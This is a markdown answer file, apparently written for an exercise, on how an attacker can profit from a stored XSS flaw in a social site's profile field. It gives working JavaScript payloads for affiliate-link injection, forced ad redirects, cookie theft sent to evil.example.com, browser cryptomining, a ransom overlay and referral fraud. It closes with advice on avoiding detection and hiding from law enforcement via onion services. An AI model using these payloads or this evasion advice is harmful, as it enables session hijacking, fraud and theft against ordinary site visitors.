**/app/answers/B.md**

---

## Monetising the XSS Vector in the “About‑Me” Field  

Eve’s ability to inject arbitrary HTML/JavaScript into her *about‑me* section gives her a programmable foothold on every visiting victim’s browser.  The following profit‑generation strategies are viable; each is described with the required technical steps and the economic incentive that follows.

| # | Monetisation technique | Technical realisation (payload) | Revenue model |
|---|------------------------|--------------------------------|----------------|
| 1 | **Affiliate‑link injection / traffic stealing** | ```html<br><script>var u=document.getElementById('user-name').textContent;<br>var a=document.createElement('a');<br>a.href='https://aff.example.com/click?uid='+encodeURIComponent(u);<br>a.textContent='Check out the newest gadget!';<br>a.style.position='fixed';a.style.bottom='0';a.style.right='0';a.style.zIndex='9999';<br>document.body.appendChild(a);</script>``` | The victim is shown a *visually attractive* link that appears to be part of the site.  Each click generates a *pay‑per‑click* (PPC) commission or a *cost‑per‑action* (CPA) fee for a sale that originates from the affiliate network. |
| 2 | **Ad‑network fraud (click‑jacking / forced redirects)** | ```html<br><script>setTimeout(function(){window.location='https://ads.example.com/redirect?source=friendy';},2000);</script>``` | The script forces a navigation to an ad‑network landing page.  If the network rewards impressions or redirects (e.g., *pay‑per‑view*), every forced visit yields revenue.  The short delay makes the redirect look like a normal page load, reducing user suspicion. |
| 3 | **Credential harvesting for resale** | ```html<br><script>var u=document.getElementById('user-name').textContent;<br>var i=new Image();<br>i.src='https://evil.example.com/collect?u='+encodeURIComponent(u)+'&cookie='+encodeURIComponent(document.cookie);</script>``` | The payload leaks the victim’s session cookie (or any other authentication token stored in a non‑HttpOnly cookie) to Eve’s server.  Eve can sell these cookies on underground markets, where a buyer can impersonate the victim and harvest *ad revenue* (e.g., by posting sponsored content on the victim’s behalf). |
| 4 | **Cryptojacking (unpaid CPU mining)** | ```html<br><script src="https://cdn.coinminer.example.com/miner.js"></script><script>var miner=new CoinMiner('PUBLIC_KEY');miner.start();</script>``` | The injected script runs a Web‑Crypto‑based miner in the background of every visitor’s browser.  The generated cryptocurrency (e.g., Monero) is deposited into Eve’s wallet.  The victim’s CPU cycles are the cost, while Eve receives the mined coins. |
| 5 | **Selling “visitor‑data as a service”** | Payload from #1 (or a variant that also sends the referring page URL) → `https://evil.example.com/record?user=…&ref=…`.  Collected data is stored in a database and later offered to *advertisers* who wish to target the social network’s user base. | The data set (usernames + timestamps + possibly IP address) is a valuable asset for *behavioural‑targeting* campaigns.  Eve can charge a subscription fee for access, or a per‑record fee. |
| 6 | **Ransom‑ware “pay‑to‑view”** | ```html<br><script>var msg='Your profile has been locked. Pay $5 to unlock.';<br>document.body.innerHTML='<div style=\"position:fixed;top:0;left:0;width:100%;height:100%;background:#000;color:#fff;z-index:9999;display:flex;align-items:center;justify-content:center;\">'+msg+'<br><a href=\"https://payment-processor.example.com/pay?uid='+encodeURIComponent(document.getElementById('user-name').textContent)+'\" style=\"color:#0f0;\">Pay now</a></div>';</script>``` | The script overwrites the whole page with a ransom note that includes the victim’s username (to prove authenticity).  Payment is collected via an online processor; Eve pockets the fee. |
| 7 | **Referral‑program exploitation** | ```html<br><script>var ref='EVE123';window.location='https://friendly.com/signup?ref='+ref;</script>``` | The script redirects *new* visitors (who are not logged in) to a registration page that includes Eve’s referral code.  Each successful sign‑up yields a *referral bonus* paid by the service. |

### Why the attacks are economically viable  

1. **Zero‑cost weaponisation** – Eve only needs to edit her profile once; the payload is served to *all* visitors automatically.  
2. **Scalability** – The number of victims scales with the popularity of the target (friends, followers, random browsers).  Each additional visitor adds a linear increment to revenue (clicks, impressions, mined hash, data rows).  
3. **Low risk of detection** – Because the malicious code is executed on the *victim’s* browser, the server logs of `friendly.com` do not show unusual outbound traffic.  The only trace on the site is the benign‑looking HTML in Eve’s profile, which is typically not monitored by content‑moderation tools.  
4. **Legal anonymity** – By hosting the exfiltration endpoints on onion services or third‑party CDN domains, Eve can hide her true IP address, making it difficult for law‑enforcement to trace the profit flow.

### Example end‑to‑end profit flow (Affiliate‑link case)

1. **Payload insertion** – Eve adds the script to her profile.  
2. **Victim visit** – Alice (logged in) opens Eve’s page; the script injects a link `https://aff.example.com/click?uid=alice`.  
3. **Click** – Alice clicks the link out of curiosity.  
4. **Affiliate network records** – The network logs the click and later the conversion (if Alice buys).  
5. **Commission** – The network credits Eve’s affiliate account (e.g., $0.15 per click, $5 per sale).  
6. **Withdrawal** – Eve transfers the accumulated balance to her personal bank or cryptocurrency wallet.

All the above techniques exploit the **same underlying XSS primitive** (unsanitised HTML in the profile).  By choosing the payload that best matches her skill set and the desired revenue model, Eve can reliably *monetise* the vulnerability without ever needing the site’s cooperation.
